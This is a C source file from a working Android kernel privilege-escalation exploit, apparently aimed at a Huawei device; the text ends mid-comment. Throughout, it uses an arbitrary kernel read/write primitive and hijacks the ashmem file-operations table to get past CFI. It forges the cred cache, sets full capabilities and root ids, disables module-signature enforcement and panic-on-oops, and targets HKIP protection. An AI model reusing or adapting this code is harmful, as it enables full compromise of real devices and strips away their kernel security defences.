/*
 * fops — CFI helpers + try_cfi_stage cred/fk3/rootsvc orchestration.
 * Layer: orchestration.
 * Target-agnostic logic; all device-specific offsets live in target.h.
 */
#include "common.h"
#include "exp64/payload.h"
#include <poll.h>
#include <dirent.h>
#include <sys/ioctl.h>
#include <sys/un.h>
#include <grp.h>
#include <termios.h>
#include <fnmatch.h>

#include "relay.h"
#include "hvc_rw.h"
#include "selinux_spoof.h"

#define PSELECT_CFI_ROUTE_ATTEMPTS 24

/*
 * The in-process pselect route
 */

atomic_int cfi_stage_done;
atomic_int exploit_abort;
ssize_t cfi_write_ret = -1;
ssize_t cfi_read_ret = -1;
ssize_t cfi_read_slot_ret = -1;
ssize_t cfi_owner_ret = -1;
ssize_t cfi_restore_ret = -1;
/* Set when a failed CFI stage could not put ashmem_misc.fops back.  A later
 * attempt in the same boot would then open /dev/ashmem with f_op == NULL and
 * any close() of that fd dies in filp_close -> CFI failure -> blackbox reboot
 * (pstore 127s, target 0x30).  The supervisor must not retry in that state. */
int cfi_restore_failed;
uint64_t fops_before;
uint64_t fops_after;
int cfi_attempts;
int pipe_stage_attempts;
int cfi_dirty_seen;
int cfi_last_step;
int cfi_last_errno;
int kaslr_done;
uint64_t kaslr_base;
uint64_t kaslr_slide;
uint64_t slide_bootid_before;
uint64_t slide_bootid_after;
uint64_t slide_bootid_want;
ssize_t slide_bootid_restore_ret = -1;
int g_exp64_pid; /* set by api.c on child completion */

int repair_fake_fops_llseek(int fd) {
  uint64_t llseek = text_addr(NOOP_LLSEEK);
  uint64_t after = 0;
  uintptr_t slot = fake_fops + FOPS_LLSEEK_OFF;
  errno = 0;
  ssize_t wr = configfs_write_once(fd, slot, &llseek, sizeof(llseek));
  int wr_errno = errno;
  errno = 0;
  ssize_t rd = configfs_read_once(fd, slot, &after, sizeof(after));
  int rd_errno = errno;
  int ok =
      wr == (ssize_t)sizeof(llseek) && rd == (ssize_t)sizeof(after) && after == llseek;
  pr_info("cfi repair llseek ok=%d wr=%zd(%d) rd=%zd(%d) after=%016llx "
          "want=%016llx\n",
          ok, wr, wr_errno, rd, rd_errno, (unsigned long long)after,
          (unsigned long long)llseek);
  return ok;
}

/* ★ 2026-11-29 诊断：configfs 通道坏（probe ENOTTY）时，用 rb_erase oracle
 * 读 ashmem_misc.fops 的当前值：写 boot_id random_table[].data = misc_fops，
 * 之后 /proc/sys/kernel/random/boot_id 的 UUID 文本前 8 字节即该地址内容。
 * 判定：=fake_fops（写成功页坏）/=垃圾（写错值）/=原值（没写）。 */
static void diag_oracle_read_misc_fops(void) {
  setenv("EXP_TREE_TARGET_IMG", "0xffffffc013e39cdc", 1); /* boot_id data */
  setenv("EXP_TREE_VALUE_IMG", "0xffffffc013b02ac8", 1);  /* &ashmem_misc.fops */
  uint64_t dbuf[EXP_BUFFER_WORDS];
  build_exp_buffer_fops(dbuf);
  int rc = exp_stack_once(dbuf);
  unsetenv("EXP_TREE_TARGET_IMG");
  unsetenv("EXP_TREE_VALUE_IMG");
  pr_warning("diag: oracle exp rc=%d errno=%d\n", rc, errno);
  if (rc == 0) {
    int bfd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
    if (bfd >= 0) {
      char bl[64];
      ssize_t bn = read(bfd, bl, sizeof(bl) - 1);
      close(bfd);
      if (bn > 0) {
        bl[bn] = 0;
        pr_warning("diag: misc_fops via boot_id = %s\n", bl);
      }
    }
  }
}

int restore_slide_boot_id(int fd) {
  /* random_table[4].data == sysctl_bootid (verified in the image at
   * 0xffffffc013acb880 / 0x3e39cdc); writing the canonical value back is a
   * no-op that doubles as an "arbitrary read/write works" check. */
  /* NB: SLIDE_*_DATA / SLIDE_SYSCTL_BOOTID are P0_DATA_ALIAS forms (linear
   * map, phys-load based).  canon_addr() expects a *link-time image* address,
   * so use the *_IMAGE variants — passing the alias yields garbage like
   * 0xffffff973e14b880 and the read faults the kernel. */
  uintptr_t boot_id_data = canon_addr(SLIDE_RANDOM_BOOT_ID_DATA_IMAGE);
  slide_bootid_want = canon_addr(SLIDE_SYSCTL_BOOTID_IMAGE);
  if (getenv("CFI_SKIP_BOOTID")) {
    pr_warning("cfi skip-bootid set\n");
    return 1;
  }
  pr_info("bootid: read %016zx\n", boot_id_data);
  ssize_t r0 = configfs_read_once(fd, boot_id_data, &slide_bootid_before,
                                  sizeof(slide_bootid_before));
  pr_info("bootid: read ret=%zd before=%016llx errno=%d\n", r0,
          (unsigned long long)slide_bootid_before, errno);
  pr_info("bootid: write %016zx <- %016llx\n", boot_id_data,
          (unsigned long long)slide_bootid_want);
  slide_bootid_restore_ret = configfs_write_once(fd, boot_id_data, &slide_bootid_want,
                                                 sizeof(slide_bootid_want));
  pr_info("bootid: write ret=%zd errno=%d\n", slide_bootid_restore_ret, errno);
  configfs_read_once(fd, boot_id_data, &slide_bootid_after, sizeof(slide_bootid_after));
  pr_info("slide restore boot_id data pid=%d ret=%zd before=%016llx "
          "want=%016llx after=%016llx errno=%d\n",
          getpid(), slide_bootid_restore_ret, (unsigned long long)slide_bootid_before,
          (unsigned long long)slide_bootid_want, (unsigned long long)slide_bootid_after,
          errno);
  int boot_id_restored = slide_bootid_restore_ret == (ssize_t)sizeof(slide_bootid_want) &&
                         slide_bootid_after == slide_bootid_want;

#ifdef SLIDE_RB_PARENT_TYPE_RESTORE
  uintptr_t parent_type = canon_addr(SLIDE_LOGGERS_0_1_IMAGE) + sizeof(uint64_t);
  uint64_t type_before = 0;
  uint64_t type_after = 0;
  uint64_t type_want = SLIDE_RB_PARENT_TYPE_RESTORE;
  configfs_read_once(fd, parent_type, &type_before, sizeof(type_before));
  ssize_t type_restore_ret =
      configfs_write_once(fd, parent_type, &type_want, sizeof(type_want));
  configfs_read_once(fd, parent_type, &type_after, sizeof(type_after));
  pr_info("slide restore rb parent type pid=%d ret=%zd before=%016llx "
          "want=%016llx after=%016llx errno=%d\n",
          getpid(), type_restore_ret, (unsigned long long)type_before,
          (unsigned long long)type_want, (unsigned long long)type_after, errno);
  return boot_id_restored && type_restore_ret == (ssize_t)sizeof(type_want) &&
         type_after == type_want;
#else
  return boot_id_restored;
#endif
}

static void gid0_dbg(const char *fmt, ...);

/* Two-phase cred_jar takeover, split across processes because the worker's
 * SVC_SID (init) domain is denied the ashmem ioctl the configfs primitive
 * needs:
 *   parent: gid0_arm_fake_jar()  -> cred_jar points at our fake cache
 *   worker: setresuid(0)         -> prepare_creds() hands out fobj
 *   parent: gid0_finish_fake_jar() -> fobj->security = inherited blob, restore
 *   worker: setresuid(0)         -> live cred with the inherited domain
 * With unchanged ids neither syscall needs a capability, and both commits run
 * hkip_update_xid_root() on creds whose uid/gid bits are already set. */
/* Two-phase cred_jar takeover.  NOTE: the fake cache's cpu_slab is only valid
 * on CORE, so the global cred_jar must be restored ASAP after the worker's
 * commit -- any other CPU allocating a cred inside the window walks a bogus
 * per-cpu slab (kmem_cache_alloc freelist poison).  A per-cpu-freelist hijack
 * would remove the race, but it requires READING the real cred_jar's internals
 * (cpu_slab/offset/random), which HARDENED_USERCOPY forbids via the configfs
 * read path (usercopy_abort on the 'kmem_cache' slab object, pstore 211s).
 * So we keep the fake-jar swap and keep the window as tight as possible. */
static int gid0_arm_fake_jar(int fd, uint64_t *real_jar_out) {
  /* Must run on the same CPU the worker is pinned to (CORE): the fake cache's
   * cpu_slab is `fake_cpu_slab - __per_cpu_offset[cpu]`. */
  cpu_set_t acs;
  CPU_ZERO(&acs);
  CPU_SET(CORE, &acs);
  sched_setaffinity(0, sizeof(acs), &acs);
  unsigned cpu = 0;
  syscall(SYS_getcpu, &cpu, NULL, NULL);
  uint64_t poff = 0;
  configfs_read_once(fd, canon_addr(PER_CPU_OFFSET) + cpu * 8, &poff, sizeof(poff));
  pr_success("gid0: arm cpu=%u poff=%016llx fcache=%016llx fcpu=%016llx fobj=%016llx\n",
             cpu, (unsigned long long)poff, (unsigned long long)(page_base + 0x2000),
             (unsigned long long)(page_base + 0x2100),
             (unsigned long long)(page_base + 0x2200));
  uint64_t real_jar = 0;
  if (configfs_read_once(fd, canon_addr(CRED_JAR_SYM), &real_jar, sizeof(real_jar)) !=
      8) {
    return 0;
  }
  uintptr_t fcache = page_base + 0x2000;
  uintptr_t fcpu = page_base + 0x2100;
  uintptr_t fobj = page_base + 0x2200;
  unsigned char cb[0x100];
  memset(cb, 0, sizeof(cb));
  put64(cb, 0x00, (uint64_t)(fcpu - (uintptr_t)poff));
  put32(cb, 0x1c, 0xa8);
  for (size_t o = 0; o < sizeof(cb); o += 0x38) {
    size_t n = sizeof(cb) - o;
    if (n > 0x38) {
      n = 0x38;
    }
    configfs_write_once(fd, fcache + o, cb + o, n);
  }
  unsigned char ub[0x18];
  memset(ub, 0, sizeof(ub));
  put64(ub, 0x00, fobj);
  put64(ub, 0x10, fcpu);
  configfs_write_once(fd, fcpu, ub, sizeof(ub));
  uint64_t enc = __builtin_bswap64((uint64_t)fobj);
  configfs_write_once(fd, fobj, &enc, sizeof(enc));
  /* ★ 2026-11-29: 在换掉 cred_jar 【之前】读回校验三块伪造结构的关键字段。
   * 它们都在我们自己的 payload 页（不是 slab 对象，configfs 读安全）。
   * 一旦不匹配就【完全不碰 cred_jar】直接返回 0：宁可这一次放弃提权，
   * 也绝不把内核带进一个字段错误的伪造 cache（那必然是 BUG/panic，
   * 因为下一次 cred 分配就会走进它）。 */
  {
    uint64_t v_cpu_slab = 0, v_freelist = 0, v_page = 0, v_enc = 0;
    uint32_t v_obj32 = 0;
    configfs_read_once(fd, fcache + 0x00, &v_cpu_slab, 8);
    configfs_read_once(fd, fcache + 0x1c, &v_obj32, 4);
    configfs_read_once(fd, fcpu + 0x00, &v_freelist, 8);
    configfs_read_once(fd, fcpu + 0x10, &v_page, 8);
    configfs_read_once(fd, fobj, &v_enc, 8);
    uint64_t want_cpu = (uint64_t)(fcpu - (uintptr_t)poff);
    pr_success("gid0: verify cache.cpu_slab=%016llx(w %016llx) obj_size=%08x "
               "cpu.freelist=%016llx(w %016llx) cpu.page=%016llx(w %016llx) "
               "enc=%016llx(w %016llx)\n",
               (unsigned long long)v_cpu_slab, (unsigned long long)want_cpu, v_obj32,
               (unsigned long long)v_freelist, (unsigned long long)fobj,
               (unsigned long long)v_page, (unsigned long long)fcpu,
               (unsigned long long)v_enc, (unsigned long long)enc);
    if (v_cpu_slab != want_cpu || v_obj32 != 0xa8 || v_freelist != fobj ||
        v_page != fcpu || v_enc != enc) {
      pr_warning("gid0: ARM VERIFY FAILED -> cred_jar untouched (safe abort)\n");
      return 0;
    }
  }
  uint64_t fj = fcache;
  if (configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &fj, sizeof(fj)) != 8) {
    uint64_t rj = real_jar;
    configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &rj, sizeof(rj));
    return 0;
  }
  *real_jar_out = real_jar;
  return 1;
}

static void gid0_finish_fake_jar(int fd, uint64_t real_jar, uintptr_t target_sec,
                                 uintptr_t fobj) {
  if (target_sec && (target_sec >> 48) == 0xffffULL) {
    configfs_write_once(fd, fobj + CRED_SECURITY_OFF, &target_sec, sizeof(target_sec));
  }
  uint64_t rj = real_jar;
  configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &rj, sizeof(rj));
}

static void gid0_dbg(const char *fmt, ...) {
  int f = open("/dev/.hagisk_dev/gid0.dbg", O_WRONLY | O_CREAT | O_APPEND, 0666);
  if (f < 0) {
    return;
  }
  char b[256];
  va_list ap;
  va_start(ap, fmt);
  int n = vsnprintf(b, sizeof(b), fmt, ap);
  va_end(ap);
  if (n > 0) {
    ssize_t w = write(f, b, (size_t)n);
    (void)w;
  }
  close(f);
}

/* Post-exploit PI cleanup: the waiter thread's task->pi_blocked_on still
 * references the consumed fake waiter on its frozen kernel stack.  A later
 * PI chain walk that reaches it re-enters our stale tree and oopses
 * (rt_mutex_adjust_prio_chain+0x1f8 ldar [x25], x25=[pi_state+0x38]=NULL,
 * victim = exp64 thread, pstore 389s).  Null the pointer through the
 * physical (hvc) path -- task_struct via copy_*_user trips HARDENED_USERCOPY.
 * Locate: leader task by pid via init_task.tasks@0x538/pid@0x640; thread
 * circle via thread_node (offset derived by matching tgid+comm); pi_blocked_on
 * by the stamped-waiter signature waiter+0x30 == fake_task (page_base+0x2380,
 * stack.c efds+16). */
static void hvc3_pi_cleanup(int fd, uintptr_t page_base, int child) {
  if (child <= 0)
    return;
  struct hvc_rw h = {.fd = fd, .blk = (uintptr_t)~0ULL};
  uintptr_t ft = page_base + 0x2380;
  uintptr_t it = canon_addr(SLIDE_INIT_TASK_IMAGE);
  uintptr_t L = 0;
  uint64_t nx = 0;
  if (hvc_read_at(&h, it + TS_TASKS_OFF, &nx, 8) != 0)
    return;
  for (int g = 0; g < 8192 && nx && nx != it + TS_TASKS_OFF; g++) {
    uintptr_t t = (uintptr_t)nx - 0x538;
    uint32_t pid = 0;
    if (hvc_read_at(&h, t + TS_PID_OFF, &pid, 4) != 0)
      break;
    if ((int)pid == child) {
      L = t;
      break;
    }
    if (hvc_read_at(&h, (uintptr_t)nx, &nx, 8) != 0)
      break;
  }
  if (!L) {
    pr_warning("pi_clean: leader pid=%d not found\n", child);
    return;
  }
  int tn = -1;
  for (int off = 0x540; off < 0x7f0; off += 8) {
    uint64_t e = 0;
    uint32_t tgid = 0;
    char cm[16];
    if (hvc_read_at(&h, L + off, &e, 8) != 0 || !e || e == L + (uint64_t)off)
      continue;
    uintptr_t T = (uintptr_t)e - off;
    if (hvc_read_at(&h, T + TS_TGID_OFF, &tgid, 4) != 0 || (int)tgid != child)
      continue;
    memset(cm, 0, sizeof(cm));
    if (hvc_read_at(&h, T + TS_COMM_OFF, cm, 15) != 0)
      continue;
    if (strncmp(cm, "cve-exp64", 9) == 0) {
      tn = off;
      break;
    }
  }
  if (tn < 0) {
    pr_warning("pi_clean: thread_node offset not found\n");
    return;
  }
  int nulled = 0;
  uint64_t e = 0;
  if (hvc_read_at(&h, L + tn, &e, 8) != 0)
    return;
  for (int g = 0; g < 64 && e && (uintptr_t)(e - tn) != L; g++) {
    uintptr_t T = (uintptr_t)e - tn;
    /* Fast path: task_struct->pi_blocked_on is known to sit at +0x900 on
     * this build.  Only fall back to the blind window when that slot does
     * not hold our stamped waiter (saves ~120 hvc reads per task). */
    uint64_t P = 0, tk = 0;
    if (hvc_read_at(&h, T + TS_PI_BLOCKED_ON_OFF, &P, 8) == 0 &&
        P >= 0xffffff8000000000ULL && P < 0xffffffc000000000ULL &&
        hvc_read_at(&h, (uintptr_t)P + FAKE_WAITER_TASK_OFF, &tk, 8) == 0 && tk == ft) {
      uint64_t zero = 0;
      if (hvc_write_at(&h, T + TS_PI_BLOCKED_ON_OFF, &zero, 8) == 0) {
        uint64_t chk = 1;
        hvc_read_at(&h, T + TS_PI_BLOCKED_ON_OFF, &chk, 8);
        if (!chk) {
          pr_success("pi_clean: task %016llx pi_blocked_on@+0x%x nulled\n",
                     (unsigned long long)T, 0x900);
          nulled++;
        }
      }
      if (hvc_read_at(&h, (uintptr_t)e, &e, 8) != 0)
        break;
      continue;
    }
    for (int po = 0x818; po < 0xD00; po += 8) {
      uint64_t P = 0, tk = 0;
      if (po == 0x900) /* already probed above */
        continue;
      if (hvc_read_at(&h, T + po, &P, 8) != 0)
        break;
      if (P < 0xffffff8000000000ULL || P >= 0xffffffc000000000ULL)
        continue;
      if (hvc_read_at(&h, (uintptr_t)P + FAKE_WAITER_TASK_OFF, &tk, 8) != 0)
        continue;
      if (tk == ft) {
        uint64_t zero = 0;
        if (hvc_write_at(&h, T + po, &zero, 8) == 0) {
          uint64_t chk = 1;
          hvc_read_at(&h, T + po, &chk, 8);
          if (!chk) {
            pr_success("pi_clean: task %016llx pi_blocked_on@+0x%x nulled\n",
                       (unsigned long long)T, po);
            nulled++;
          }
        }
        break;
      }
    }
    if (hvc_read_at(&h, (uintptr_t)e, &e, 8) != 0)
      break;
  }
  pr_info("pi_clean: done nulled=%d\n", nulled);
}

/* ★ 2026-11-29: uid=0 后立即 dump 上一次 panic 的 pstore（ramoops 跨重启保留）。
 * 纯 syscall 实现（不 exec sh，避免 init 域 exec 限制），DAC 层 uid=0 可读。 */
static void fk3_dump_pstore(void) {
  int pd = open("/sys/fs/pstore", O_RDONLY | O_DIRECTORY | O_CLOEXEC);
  if (pd < 0) {
    pr_warning("fk3: pstore dir open errno=%d\n", errno);
    return;
  }
  int ofd = open("/data/local/tmp/pstore_dump.txt",
                 O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
  DIR *pd2 = fdopendir(pd);
  struct dirent *de;
  while (pd2 && (de = readdir(pd2)) != NULL) {
    if (de->d_name[0] == '.') {
      continue;
    }
    char full[160];
    snprintf(full, sizeof(full), "/sys/fs/pstore/%s", de->d_name);
    int ffd = open(full, O_RDONLY | O_CLOEXEC);
    if (ffd < 0) {
      continue;
    }
    if (ofd >= 0) {
      char hdr[96];
      int hn = snprintf(hdr, sizeof(hdr), "\n===== %s =====\n", de->d_name);
      if (hn > 0) {
        (void)write(ofd, hdr, (size_t)hn);
      }
      char buf[4096];
      ssize_t rn;
      while ((rn = read(ffd, buf, sizeof(buf))) > 0) {
        (void)write(ofd, buf, (size_t)rn);
      }
    }
    close(ffd);
  }
  if (pd2) {
    closedir(pd2);
  }
  if (ofd >= 0) {
    close(ofd);
    pr_info("fk3: pstore dumped to /data/local/tmp/pstore_dump.txt\n");
  } else {
    pr_warning("fk3: pstore out open errno=%d\n", errno);
  }
}

/* ★ LIO_DIRECT_CRED（2026-11-29）：configfs 任意读写通道打通后，不再需要
 * fk3 的 cred_jar 劫持 + unshare + worker。直接：
 *   1) 从 init_task.tasks 链表找到自己的 task（configfs 读）
 *   2) 读 task->cred
 *   3) 写 cred->cap_effective = CAP_FULL_SET（configfs 写）
 *   4) setresuid(0,0,0) —— prepare_creds+commit_creds 走 hkip_update_xid_root
 *      的合法路径给自己 pid 置 HKIP 位（与 13_uid0_reliable 的 CAPEFF 同一机制）
 * 全程无 userns/无 fork/无 relay，失败也不会留下半劫持状态。 */
static int lio_cfg_direct_cred(int fd) {
  uint32_t mypid = (uint32_t)getpid();
  uint64_t head = canon_addr(INIT_TASK + TS_TASKS_OFF);
  uint64_t entry = 0;
  uint64_t mytask = 0;
  if (configfs_read_once(fd, head, &entry, sizeof(entry)) != (ssize_t)sizeof(entry)) {
    pr_warning("direct-cred: read init_task.tasks failed\n");
    return 0;
  }
  for (int i = 0; i < 8192; i++) {
    if (entry == head || (entry >> 48) != 0xffffULL) {
      break;
    }
    uint64_t task = entry - TS_TASKS_OFF;
    uint32_t pid = 0;
    if (configfs_read_once(fd, task + TS_PID_OFF, &pid, sizeof(pid)) != (ssize_t)sizeof(pid)) {
      break;
    }
    if (pid == mypid) {
      mytask = task;
      break;
    }
    if (configfs_read_once(fd, task + TS_TASKS_OFF, &entry, sizeof(entry)) !=
        (ssize_t)sizeof(entry)) {
      break;
    }
  }
  if (!mytask) {
    pr_warning("direct-cred: self task not found (pid=%u)\n", mypid);
    return 0;
  }
  uint64_t cred = 0;
  if (configfs_read_once(fd, mytask + TS_CRED_OFF, &cred, sizeof(cred)) !=
      (ssize_t)sizeof(cred)) {
    return 0;
  }
  if ((cred >> 48) != 0xffffULL) {
    pr_warning("direct-cred: implausible cred=%016llx\n", (unsigned long long)cred);
    return 0;
  }
  uint32_t uid_before = 0;
  configfs_read_once(fd, cred + CRED_UID_OFF, &uid_before, sizeof(uid_before));
  pr_success("direct-cred: pid=%u task=%016llx cred=%016llx uid_before=%u\n", mypid,
             (unsigned long long)mytask, (unsigned long long)cred, uid_before);
  const uint64_t caps = 0x1ffffffffffULL; /* CAP_FULL_SET */
  ssize_t w = configfs_write_once(fd, cred + CRED_CAP_EFFECTIVE_OFF, &caps, sizeof(caps));
  if (w != (ssize_t)sizeof(caps)) {
    pr_warning("direct-cred: capeff write=%zd errno=%d\n", w, errno);
    return 0;
  }
  uint64_t rb = 0;
  configfs_read_once(fd, cred + CRED_CAP_EFFECTIVE_OFF, &rb, sizeof(rb));
  pr_success("direct-cred: capeff write=%zd readback=%016llx (want %016llx)\n", w,
             (unsigned long long)rb, (unsigned long long)caps);
  if (rb != caps) {
    return 0;
  }
  errno = 0;
  int r = setresuid(0, 0, 0);
  int e = errno;
  pr_success("direct-cred: setresuid=%d errno=%d uid=%u euid=%u gid=%u\n", r, e,
             (unsigned)getuid(), (unsigned)geteuid(), (unsigned)getgid());
  if (r != 0) {
    return 0;
  }
  /* 读回 cred 确认 commit 后的 uid */
  uint32_t uid_after = 0xffffffffu;
  uint64_t cred2 = 0;
  if (configfs_read_once(fd, mytask + TS_CRED_OFF, &cred2, sizeof(cred2)) ==
          (ssize_t)sizeof(cred2) &&
      (cred2 >> 48) == 0xffffULL) {
    configfs_read_once(fd, cred2 + CRED_UID_OFF, &uid_after, sizeof(uid_after));
  }
  pr_success("direct-cred: DONE uid=%u live_cred=%016llx cred_uid=%u\n",
             (unsigned)getuid(), (unsigned long long)cred2, uid_after);
  return 1;
}

int try_cfi_stage(void) {
  cfi_attempts++;
  if (!kaslr_done) {
    /* Without the runtime image base every write target is a guess; a wrong
     * 8-byte write into .data can wedge the device. */
    cfi_last_step = 12;
    cfi_last_errno = 0;
    return 0;
  }
  int fd = open_ashmem_device();
  pr_success("cfi: ashmem fd=%d path=%s errno=%d\n", fd, ashmem_path, fd < 0 ? errno : 0);
  /* ★ 探针：用标准 ASHMEM_SET_NAME/GET_NAME 判定 fd 的真实 f_op。
   *   SET_NAME 成功 + GET_NAME 回读一致  -> fd 是真 ashmem（未劫持）
   *   SET_NAME ENOTTY                    -> f_op 已被换成 fake_fops 但表内容不对
   * 这是区分「没劫持(ret=0)」和「劫持了但表坏(ret=-1 ENOTTY)」的唯一手段。 */
  if (fd >= 0) {
    char pn[256];
    char pn2[256];
    memset(pn, 0, sizeof(pn));
    memset(pn2, 0, sizeof(pn2));
    strcpy(pn, "PROBE1");
    errno = 0;
    int r1 = ioctl(fd, 0x41007701u, pn);
    int e1 = errno;
    errno = 0;
    int r2 = ioctl(fd, 0x81007702u, pn2);
    int e2 = errno;
    pr_success("cfi: probe SET_NAME=%d/%d GET_NAME=%d/%d name='%.16s'\n", r1, e1, r2,
               e2, pn2);
  }
  int dirty = 0;
  int can_read_back = 0;
  /* pread==0 is real-ashmem read_iter EOF: misc.fops was NEVER hijacked, so
   * there is nothing to restore and the boot is safe to retry.  Only a
   * hijacked-but-wrong table (ret>0 mismatch / ret<0) needs restore+poison. */
  int not_hijacked = 0;

  if (fd < 0) {
    cfi_last_step = 11;
    cfi_last_errno = errno;
    return 0;
  }

  uintptr_t misc_fops = canon_addr(ASHMEM_MISC_FOPS);
  uint64_t pre_fops = 0;
  ssize_t pre_rb = configfs_read_once(fd, misc_fops, &pre_fops, sizeof(pre_fops));
  if (pre_rb != (ssize_t)sizeof(pre_fops) || pre_fops != fake_fops) {
    pr_warning("cfi misc_fops mismatch ret=%zd target=%016zx "
               "read=%016llx want=%016zx errno=%d\n",
               pre_rb, misc_fops, (unsigned long long)pre_fops, fake_fops, errno);
    fops_before = pre_fops;
    not_hijacked = (pre_rb == 0);
    cfi_last_step = 4;
    cfi_last_errno = errno;
    /* 2026-11-29：oracle 诊断已移除 —— ENOTTY 时的第三次 exp64 与
     * 残留 pi 状态冲突实测致崩（诊断本身成为崩溃源）。ENOTTY 直接
     * poison + 跨重启重试。 */
    goto fail;
  }

  char payload[] = "CFI_FRIENDLY_CONFIGFS_BIN_WRITE_OK";
  ssize_t n = configfs_write_once(fd, binwrite_target, payload, sizeof(payload));
  cfi_write_ret = n;
  pr_info("cfi write ret=%zd errno=%d\n", n, errno);
  if (n != (ssize_t)sizeof(payload)) {
    cfi_last_step = 1;
    cfi_last_errno = errno;
    goto fail;
  }
  dirty = 1;
  cfi_dirty_seen = 1;

  /* exp64 rb-write collateral: fake_fops.llseek (+0x08, the "parent" rb
   * node's rb_right during the one-child erase) now holds the write target
   * address, so a lseek() on an ashmem fd would branch into .data.  Repair it
   * through the intact .write slot.  Best-effort only: the read-back can fail
   * on kernels where the forged configfs_buffer layout differs, and the real
   * verification of both primitives is the CFI read below. */
  if (!repair_fake_fops_llseek(fd)) {
    pr_warning("cfi llseek repair incomplete (continuing)\n");
    cfi_last_step = 2;
    cfi_last_errno = errno;
  }

  can_read_back = 1;

  char readback[sizeof(payload)];
  memset(readback, 0, sizeof(readback));
  ssize_t r = configfs_read_once(fd, binwrite_target, readback, sizeof(readback));
  cfi_read_ret = r;
  pr_info("cfi read ret=%zd errno=%d\n", r, errno);
  if (r != (ssize_t)sizeof(readback) || memcmp(readback, payload, sizeof(payload)) != 0) {
    cfi_last_step = 3;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t original_fops = canon_addr(ASHMEM_FOPS);
  pr_info("cfi step: restore misc_fops=%016zx <- %016llx\n", misc_fops,
          (unsigned long long)original_fops);
  ssize_t restore =
      configfs_write_once(fd, misc_fops, &original_fops, sizeof(original_fops));
  pr_info("cfi step: restore done ret=%zd errno=%d\n", restore, errno);
  cfi_restore_ret = restore;
  if (restore != (ssize_t)sizeof(original_fops)) {
    cfi_last_step = 5;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t before = 0;
  ssize_t rb = configfs_read_once(fd, misc_fops, &before, sizeof(before));
  fops_before = before;
  if (rb != (ssize_t)sizeof(before) || before != original_fops) {
    cfi_last_step = 6;
    cfi_last_errno = errno;
    goto fail;
  }

  pr_info("cfi step: slide boot_id restore\n");
  if (!restore_slide_boot_id(fd)) {
    cfi_last_step = 10;
    cfi_last_errno = errno;
    goto fail;
  }

  if (!kaslr_done) {
    cfi_last_step = 9;
    cfi_last_errno = errno;
    goto fail;
  }

  /* Live verification of init_task and task_struct offsets from bootunpack */
  {
    uintptr_t it = canon_addr(INIT_TASK);
    char comm[16];
    memset(comm, 0, sizeof(comm));
    configfs_read_once(fd, it + TS_COMM_OFF, comm, sizeof(comm) - 1);

    uint32_t pid_tgid[2] = {0xdead, 0xdead};
    configfs_read_once(fd, it + TS_PID_OFF, pid_tgid, sizeof(pid_tgid));

    uint64_t creds[2] = {0, 0};
    configfs_read_once(fd, it + TS_REAL_CRED_OFF, creds, sizeof(creds));

    uint64_t tasks_ptrs[2] = {0, 0};
    configfs_read_once(fd, it + TS_TASKS_OFF, tasks_ptrs, sizeof(tasks_ptrs));

    pr_success("[ADB_VERIFY] init_task @ %016zx: comm=\"%s\" pid=%u tgid=%u\n", it, comm,
               pid_tgid[0], pid_tgid[1]);
    pr_success(
        "[ADB_VERIFY] real_cred=%016llx cred=%016llx (expected init_cred=%016zx)\n",
        (unsigned long long)creds[0], (unsigned long long)creds[1],
        canon_addr(INIT_CRED));
    pr_success("[ADB_VERIFY] tasks.next=%016llx tasks.prev=%016llx "
               "(self_init_task+0x538=%016zx)\n",
               (unsigned long long)tasks_ptrs[0], (unsigned long long)tasks_ptrs[1],
               it + TS_TASKS_OFF);
  }

  /* ★★ 2026-11-29 KSU 加载铺路：清零 sig_enforce / modules_disabled。
   * 华为的模块加载门：insmod 未签名 .ko 时 sig_enforce=1 会拒绝。
   * 符号经 vmlinux nm 权威验证：
   *   sig_enforce     @ 0x03834858（注意：不是 13_uid0_reliable 历史值 0x3e834858）
   *   modules_disabled @ 0x03df5c14
   *   module_blacklist @ 0x03df5c18
   * 三者都是 .data 普通变量，configfs 可安全写。 */
  {
    uint32_t z32b = 0;
    ssize_t ws = configfs_write_once(fd, canon_addr(KIMAGE_TEXT_BASE + 0x03834858ULL), &z32b, 4);
    uint32_t rs1 = 0xffffffffu;
    configfs_read_once(fd, canon_addr(KIMAGE_TEXT_BASE + 0x03834858ULL), &rs1, 4);
    ssize_t wm = configfs_write_once(fd, canon_addr(KIMAGE_TEXT_BASE + 0x03df5c14ULL), &z32b, 4);
    uint32_t rm1 = 0xffffffffu;
    configfs_read_once(fd, canon_addr(KIMAGE_TEXT_BASE + 0x03df5c14ULL), &rm1, 4);
    uint32_t rb1 = 0xffffffffu;
    configfs_read_once(fd, canon_addr(KIMAGE_TEXT_BASE + 0x03df5c18ULL), &rb1, 4);
    pr_success("gate: sig_enforce=%u (w=%zd) modules_disabled=%u (w=%zd) blacklist=%u\n",
               rs1, ws, rm1, wm, rb1);
  }

  /* ★★ 2026-11-29 诊断基础设施：清零 panic_on_oops / panic_on_warn。
   * 目的：让后续的 BUG()/oops 只杀当前进程而不 panic 重启设备，
   * 这样崩溃现场会留在内核 log buffer 里，可从 logcat(kernel) 读到，
   * 从而精确定位崩溃指令 —— 否则每轮只能看到 "kernel_panic,bug" 干瞪眼。
   * 两者都是 .data 普通全局变量，configfs 可直接写。 */
  {
    const uintptr_t po_off = 0x0349d158ULL; /* panic_on_oops */
    const uintptr_t pw_off = 0x03482de4ULL; /* panic_on_warn */
    uint32_t z32 = 0;
    ssize_t w1 = configfs_write_once(fd, canon_addr(KIMAGE_TEXT_BASE + po_off), &z32, 4);
    ssize_t w2 = configfs_write_once(fd, canon_addr(KIMAGE_TEXT_BASE + pw_off), &z32, 4);
    uint32_t r1 = 0xffffffffu, r2 = 0xffffffffu;
    configfs_read_once(fd, canon_addr(KIMAGE_TEXT_BASE + po_off), &r1, 4);
    configfs_read_once(fd, canon_addr(KIMAGE_TEXT_BASE + pw_off), &r2, 4);
    pr_success("diag: panic_on_oops %u->%u (w=%zd) panic_on_warn %u->%u (w=%zd)\n", 1u,
               r1, w1, 1u, r2, w2);
  }

  /* ★★ 2026-11-29 统一根因修复：hkip_uid_root_bits 全置 1。
   * 根因（静态反汇编 + 真机多轮 panic 证据）：
